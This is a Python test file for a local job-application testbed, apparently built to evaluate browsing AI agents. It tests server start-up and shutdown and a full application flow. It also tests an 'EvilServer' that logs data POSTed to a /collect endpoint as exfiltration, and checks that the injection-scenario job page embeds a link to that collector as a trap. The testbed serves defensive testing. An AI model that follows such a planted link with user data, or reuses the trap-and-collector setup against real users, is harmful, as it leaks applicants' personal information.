"""The threaded servers serve real HTTP on loopback and stop cleanly (X4, S3)."""

from __future__ import annotations

import threading

import httpx
import pytest

from testbed import JOB_FOR, EvilServer, Scenario, TestbedServer, TestbedSettings
from testbed.signals import CONFIRMATION_TEXT
from testbed.walker import Walker


def _threads() -> set[str]:
    return {t.name for t in threading.enumerate()}


def test_testbed_server_serves_and_stops() -> None:
    with TestbedServer(TestbedSettings(seed=1)) as server:
        assert server.base_url == f"http://127.0.0.1:{server.port}"
        assert "testbed-server" in _threads()
        response = httpx.get(server.url("/jobs/backend-1"), timeout=10)
        assert response.status_code == 200
        assert "Backend Engineer II" in response.text
        assert server.job_url("backend-1") == f"{server.base_url}/jobs/backend-1"
        assert server.apply_url("backend-1").endswith("/jobs/backend-1/apply")
        assert server.allowed_hosts() == ["127.0.0.1"]
        assert server.job_posting("backend-1").apply_route.url == server.apply_url("backend-1")
        assert server.settings.seed == 1
        assert server.mailer is server.testbed.mailer
        port = server.port
    assert "testbed-server" not in _threads()
    with pytest.raises(RuntimeError, match="not running"):
        _ = server.port
    with pytest.raises(httpx.TransportError):  # refused (or a timeout on Windows)
        httpx.get(f"http://127.0.0.1:{port}/", timeout=5)


def test_server_cannot_start_twice() -> None:
    server = TestbedServer()
    with server, pytest.raises(RuntimeError, match="already running"):
        server.start()


def test_url_helper() -> None:
    with TestbedServer() as server:
        assert server.url("jobs") == f"{server.base_url}/jobs"
        assert server.url() == f"{server.base_url}/"


async def test_full_flow_over_real_http() -> None:
    with TestbedServer() as server:
        async with httpx.AsyncClient(base_url=server.base_url, timeout=10) as http:
            walker = Walker(http, server.state)
            response = await walker.complete(JOB_FOR[Scenario.STANDARD])
            confirmation = await walker.follow(response)
        assert CONFIRMATION_TEXT in confirmation.text
        assert len(server.state.accepted_submissions(JOB_FOR[Scenario.STANDARD])) == 1
        link_free = server.state.sent_emails()[0]
        assert link_free.code is not None


def test_evil_server_records_hits_on_another_hostname() -> None:
    with EvilServer() as evil:
        assert evil.base_url.startswith("http://localhost:")
        assert httpx.get(evil.url("/collect"), timeout=10).status_code == 200
        posted = httpx.post(evil.url("/collect"), data={"profile": "Asha Test"}, timeout=10)
        assert posted.status_code == 200
        hits = evil.sink.hits()
        assert [(h.method, h.path) for h in hits] == [("GET", "/collect"), ("POST", "/collect")]
        assert not hits[0].carries_data
        assert [h.body for h in evil.sink.exfiltrations()] == ["profile=Asha+Test"]
        evil.sink.clear()
        assert evil.sink.hits() == []


def test_injection_points_at_the_evil_server() -> None:
    with EvilServer() as evil, TestbedServer(TestbedSettings(evil_base_url=evil.base_url)) as tb:
        page = httpx.get(tb.job_url(JOB_FOR[Scenario.INJECTION]), timeout=10)
        assert f"{evil.base_url}/collect?src=" in page.text
        assert evil.sink.hits() == [], "rendering the trap sends nothing anywhere"
